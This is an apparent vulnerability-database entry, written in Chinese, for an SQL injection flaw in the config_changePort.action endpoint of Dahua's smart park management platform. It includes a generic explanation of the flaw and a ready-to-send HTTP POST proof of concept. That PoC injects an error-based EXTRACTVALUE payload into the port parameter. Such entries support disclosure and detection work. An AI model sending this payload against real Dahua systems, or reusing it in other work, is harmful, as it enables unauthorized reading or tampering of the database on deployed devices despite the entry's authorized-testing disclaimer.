---
title: 大华智慧园区综合管理平台 config_changePort SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2026-08-07 15:42:06'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/0c62427f-5e4e-4062-bae6-f1b33a234b39
biupoc_url: https://poc.biu.life/ti/PHLnu74NwDPHcCD2n7DFzz5iLxye8AU_2MerIWICLX4EQmJAMRKZTPzAGJJ_EA3IYzNgZrg1JdyqQcskekIMJwX7cRChfSmT2AuYYST4QiijCUvKrEABxsjYV6wO0J11kA
references: []
---

# 大华智慧园区综合管理平台 config_changePort SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PHLnu74NwDPHcCD2n7DFzz5iLxye8AU_2MerIWICLX4EQmJAMRKZTPzAGJJ_EA3IYzNgZrg1JdyqQcskekIMJwX7cRChfSmT2AuYYST4QiijCUvKrEABxsjYV6wO0J11kA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2026-08-07 15:42:06
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /admin/config_changePort.action HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded

port=1%27%20XOR%20EXTRACTVALUE(1,CONCAT(0x7e,md5(11029),0x7e))%20XOR%20%271%27=%271&httpsPort=631
```

独立文件：[`pocs/2026/2026_大华智慧园区综合管理平台-config-changeport-sql注入漏洞.http`](../../pocs/2026/2026_大华智慧园区综合管理平台-config-changeport-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/0c62427f-5e4e-4062-bae6-f1b33a234b39
- 无
